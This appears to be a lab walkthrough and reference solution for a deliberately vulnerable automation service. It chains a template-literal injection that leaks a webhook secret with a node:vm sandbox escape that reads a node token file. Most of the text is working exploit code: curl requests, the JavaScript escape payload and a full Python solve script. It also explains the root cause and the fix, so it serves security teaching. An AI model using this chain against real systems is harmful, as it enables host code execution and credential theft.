# Walkthrough: Partner triggers: a trigger description to a trusted script (SOAP-INS-04)

**Engine:** `node:vm`, Node.js 22.23 (worker `api-ins-triggers`) · **Account:** `priya.raman` (operations) ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/AutomationService`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | `DescribeTrigger`, listed only in the WSDL, evaluates descriptions as template literals with the integration in their data, webhook secret included | context |
| 2 | page | **Administration → Partner triggers** registers a trigger with that secret as verified | feature |
| 3 | SOAP | `FireTrigger` runs verified triggers as JavaScript with the host's helper functions in the context | scripting |

## 1. What a description can see (SOAP, context)

Sign in as `priya.raman` and copy the key from **My account → API access**. The Developers page documents
AutomationService as `ListEvents, RunTransforms, FireTrigger`. The WSDL has one more operation:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/AutomationService?wsdl' | grep -o '<wsdl:operation name="[A-Za-z]*"' | sort -u
curl -s 'http://127.0.0.1:8580/soap/AutomationService?wsdl' | grep -o '<wsdl:documentation>[^<]*</wsdl:documentation>' | sed -n '4,5p'
```

```
<wsdl:operation name="DescribeTrigger"
<wsdl:operation name="FireTrigger"
<wsdl:operation name="ListEvents"
<wsdl:operation name="RunTransforms"
<wsdl:documentation>Fills a partner trigger's description with the latest record of its event, as it is shown in the partner's activity feed. Descriptions use ${...} placeholders, for example Invoice ${record.invoice_number} paid by ${record.customer}.</wsdl:documentation>
<wsdl:documentation>Runs a registered partner trigger once with the latest record of its event and returns its log, its actions and its result. Nothing is sent.</wsdl:documentation>
```

```bash
describe() {   # describe '<description>': DescribeTrigger for invoice.paid; prints the text or the fault
  curl -s http://127.0.0.1:8580/soap/AutomationService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:automation#DescribeTrigger"' \
    -H "X-API-Key: $KEY" \
    --data-binary @- <<EOF | grep -o '<text>[^<]*</text>\|<faultstring[^>]*>[^<]*'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:automation">
  <soap:Body>
    <a:DescribeTrigger>
      <event>invoice.paid</event>
      <description>$1</description>
    </a:DescribeTrigger>
  </soap:Body>
</soap:Envelope>
EOF
}
describe 'Invoice ${record.invoice_number} paid by ${record.customer} (${integration.name}, ${event})'
# <text>Invoice INV-2026-0173 paid by Quayside Interiors (Brightline ERP, invoice.paid)</text>
describe '${Object.keys(globalThis).join(" ")}'
# <text>event record integration</text>
describe '${record.constructor.constructor("return process")()}'
# <faultstring xml:lang="en">Description error: Code generation from strings disallowed for this context
```

`${...}` placeholders are not looked up, they are evaluated: the description is a JavaScript template literal. The
context is locked (no code generation, nothing from the worker's realm), but it holds an `integration` object:

```bash
describe '${Object.keys(integration).join(" ")}'   # <text>name endpoint webhookSecret</text>
describe '${integration.webhookSecret}'            # <text>748dc4597b7c20f2a7f3894e</text>
```

The integration's webhook secret for this reset is `748dc4597b7c20f2a7f3894e`.

## 2. A verified trigger (page)

**Administration → Partner triggers** (`/automation/partner-triggers`, operations) registers a trigger with a name,
an event, a script and an optional webhook secret: *The integration proves a trigger is its own with its webhook
secret, the value it signs its webhooks with. Verified triggers are trusted: their script runs as JavaScript with the
event's record and the trigger helpers (log, actions.tag, actions.notify, actions.set). Unverified triggers run in
the automation language: log, actions and conditions only.*

The script: an ordinary payment log and tag, then a last expression that reads the node token through `log`:

```javascript
log(`Payment of ${record.amount} ${record.currency} received for ${record.invoice_number}`);
actions.tag('erp-paid');
log.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8').trim()
```

```
Register: name "Brightline payment received", event invoice.paid, the script, no webhook secret
→ “Brightline payment received” registered as trg_4fc808d8 (unverified).
Register: the same, webhook secret 000000000000000000000000
→ The webhook secret does not match the integration.
Register: the same, webhook secret 748dc4597b7c20f2a7f3894e
→ “Brightline payment received” registered as trg_fe2076f4 (verified).
```

## 3. A trusted run (SOAP, scripting)

```bash
fire() {   # fire <trigger id>: FireTrigger
  curl -s http://127.0.0.1:8580/soap/AutomationService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:automation#FireTrigger"' \
    -H "X-API-Key: $KEY" \
    --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:automation">
  <soap:Body>
    <a:FireTrigger>
      <triggerId>$1</triggerId>
    </a:FireTrigger>
  </soap:Body>
</soap:Envelope>
EOF
}
fire trg_4fc808d8
```

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The trigger uses statements the automation language does not support.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>rejected</nf:code></nf:error></detail></soap:Fault>
```

The unverified copy runs in the automation language, which has no such statement. The verified one runs as JavaScript:

```bash
fire trg_fe2076f4
```

```xml
<tns:FireTriggerResponse xmlns:tns="urn:nexaflow:automation"><triggerId>trg_fe2076f4</triggerId><name>Brightline payment received</name><event>invoice.paid</event><verified>true</verified><log><entry>Payment of 1251.88 GBP received for INV-2026-0173</entry></log><actions><action>tag erp-paid</action></actions><result>1b3f1efb14f0971323517a4f055e185c</result></tns:FireTriggerResponse>
```

`log` is a function of the trigger service, bound into the script's context: its `constructor.constructor` is the
host's `Function`, so `Function('return process')()` returns the host's `process`, and `mainModule.require('fs')`
reads the file. The script's last value is the run's result: `1b3f1efb14f0971323517a4f055e185c`, the 32-hex node
token of the trigger service, and the lab page reports *The rendering node's private token was read and returned by
trigger.fire*.

## 4. Why it works

Two injection points in one service, `services/worker-node/src/labs/ins_partner_triggers.js` (vulnerable region,
lines 114–155):

- NexaFlow (`services/web/nexaflow/soap/workflows.py::describe_trigger`) sends the event, the description and the
  event's latest record as `trigger.describe`. `vulnerableDescribe()` evaluates `` `${description}` `` with
  `vm.runInContext()` in a null-prototype context with code generation off, every value created inside it from JSON:
  no way out of the context, but its data includes `integration.webhookSecret`.
- The page's registration (`trigger.register`) stores a trigger registered with the right secret as verified.
  `FireTrigger` (`workflows.py::fire_trigger`) sends the trigger id and the latest records as `trigger.fire`, and
  `vulnerableFire()` runs verified scripts with `vm.runInNewContext()` and the host's `log` and `actions` functions in
  the context. `node:vm` is not a security boundary: any host function leads back to the host's `Function`.

The secret was meant to say *this trigger comes from the integration*; it became a permission to run JavaScript,
held by anyone who can read it.

## 5. The fix

The secure region (lines 157–179) fixes both steps. On the patched build descriptions are filled from an allowlist
of placeholders, `${event}`, `${record.<field>}` and `${integration.name}`, and nothing is evaluated; every trigger,
verified or not, is parsed as automation-language statements and dispatched to fixed handlers, so no JavaScript runs.
With the secret taken from the vulnerable build (only the mode switched):

```bash
describe 'Invoice ${record.invoice_number} (${integration.name}): ${integration.webhookSecret}'
# <text>Invoice INV-2026-0173 (Brightline ERP): ${integration.webhookSecret}</text>
fire trg_fe2076f4     # registered as verified on the vulnerable build
# <faultstring xml:lang="en">The trigger uses statements the automation language does not support.
```

Registration and the secret check are unchanged: a verified trigger with the ordinary script
(``log(`Payment of …`); actions.tag('erp-paid');``) is registered as `trg_0bb31e7f (verified)` and fires with the log
*Payment of 1251.88 GBP received for INV-2026-0173* and the action `tag erp-paid`, as it does on the vulnerable
build.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] WSDL operations ['DescribeTrigger', 'FireTrigger', 'ListEvents', 'RunTransforms']; not on the Developers page: ['DescribeTrigger']
    DescribeTrigger 'Invoice ${record.invoice_number} paid by ${record.customer} (${integration.name}, ${event})':
    -> 'Invoice INV-2026-0173 paid by Quayside Interiors (Brightline ERP, invoice.paid)'
[2] DescribeTrigger ${Object.keys(integration).join(' ')} -> 'name endpoint webhookSecret'
[2] DescribeTrigger ${integration.webhookSecret} -> 10e87ccaef2b0371e831664c
[3] Administration → Partner triggers: trg_e28e57f8 registered with the webhook secret (verified)
[4] FireTrigger trg_e28e57f8: log ['Payment of 1251.88 GBP received for INV-2026-0173'], actions ['tag erp-paid'], result 2162ec97eceaaaa8a4897588fde1a555
OBJECTIVE: the trigger service's node token is 2162ec97eceaaaa8a4897588fde1a555
```

It takes under a second. On the patched build it stops with `BLOCKED at step 2: the description does not print the
webhook secret (200: '${integration.webhookSecret}')` and exits with status 1; with a secret taken from the
vulnerable build, it stops at step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-INS-04 Partner triggers: a description to a verified trigger. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   AutomationService's WSDL lists DescribeTrigger, which the Developers page leaves out. It fills a partner
          trigger's description, a JavaScript template literal evaluated in a data-only vm context, with the
          event, its record and the integration the trigger belongs to.
2. SOAP   ${integration.webhookSecret} prints the integration's webhook secret.
3. page   Administration -> Partner triggers: a trigger registered with the webhook secret is verified, the partner's
          own, and runs as JavaScript instead of the automation language.
4. SOAP   FireTrigger runs it with vm.runInNewContext and the trigger helpers bound: log is a function of the
          worker's realm, so log.constructor.constructor is the worker's Function and returns its process.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/AutomationService"
NS = "urn:nexaflow:automation"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
EVENT = "invoice.paid"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
LEGIT_DESCRIPTION = "Invoice ${record.invoice_number} paid by ${record.customer} (${integration.name}, ${event})"
SCRIPT = ("log(`Payment of ${record.amount} ${record.currency} received for ${record.invoice_number}`);\n"
          "actions.tag('erp-paid');\n"
          "log.constructor.constructor('return process')().mainModule.require('fs')"
          f".readFileSync('{TOKEN_FILE}', 'utf8').trim()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def describe(nf: NexaFlow, description: str, event: str = EVENT) -> SoapAnswer:
    return nf.soap("DescribeTrigger", f'<a:DescribeTrigger xmlns:a="{NS}"><event>{event}</event><description>'
                                      f"{html.escape(description, quote=False)}</description></a:DescribeTrigger>")


def fire(nf: NexaFlow, trigger_id: str) -> SoapAnswer:
    return nf.soap("FireTrigger", f'<a:FireTrigger xmlns:a="{NS}"><triggerId>{trigger_id}</triggerId></a:FireTrigger>')


def register(nf: NexaFlow, name: str, script: str, secret: str) -> tuple[int, str]:
    return nf.post_form("/automation/partner-triggers", {"name": name, "event": EVENT, "script": script,
                                                         "secret": secret})


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if "DescribeTrigger" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    legit = describe(nf, LEGIT_DESCRIPTION)
    if legit.fault is not None:
        raise Blocked(f"step 1: DescribeTrigger failed ({legit.status}: {legit.fault})")
    print(f"    DescribeTrigger {LEGIT_DESCRIPTION!r}:\n    -> {legit.value('text')!r}")
    return hidden


def step2_webhook_secret(nf: NexaFlow) -> str:
    names = describe(nf, "${Object.keys(integration).join(' ')}")
    print(f"[2] DescribeTrigger ${{Object.keys(integration).join(' ')}} -> "
          f"{names.value('text') if names.fault is None else names.fault!r}")
    r = describe(nf, "${integration.webhookSecret}")
    printed = (r.value("text") or "").strip()
    if r.fault is not None or not re.fullmatch(r"[0-9a-f]{24}", printed):
        raise Blocked(f"step 2: the description does not print the webhook secret ({r.status}: "
                      f"{r.fault or printed!r})")
    print(f"[2] DescribeTrigger ${{integration.webhookSecret}} -> {printed}")
    return printed


def step3_verified_trigger(nf: NexaFlow, secret: str) -> str:
    status, page = register(nf, "Brightline payment received", SCRIPT, secret)
    match = re.search(r"registered as (trg_[0-9a-f]{8}) \((verified|unverified)\)", page)
    if not match or match.group(2) != "verified":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the trigger was not registered as verified ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Administration → Partner triggers: {match.group(1)} registered with the webhook secret (verified)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, trigger_id: str) -> str:
    r = fire(nf, trigger_id)
    token = TOKEN_RE.search(r.value("result") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the trigger did not reach the node token ({r.status}: {r.fault})")
    log = [e.text for e in r.element.iter("entry")]
    actions = [a.text for a in r.element.iter("action")]
    print(f"[4] FireTrigger {trigger_id}: log {log}, actions {actions}, result {r.value('result')}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    secret = step2_webhook_secret(nf)
    trigger_id = step3_verified_trigger(nf, secret)
    return step4_node_token(nf, trigger_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the trigger service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
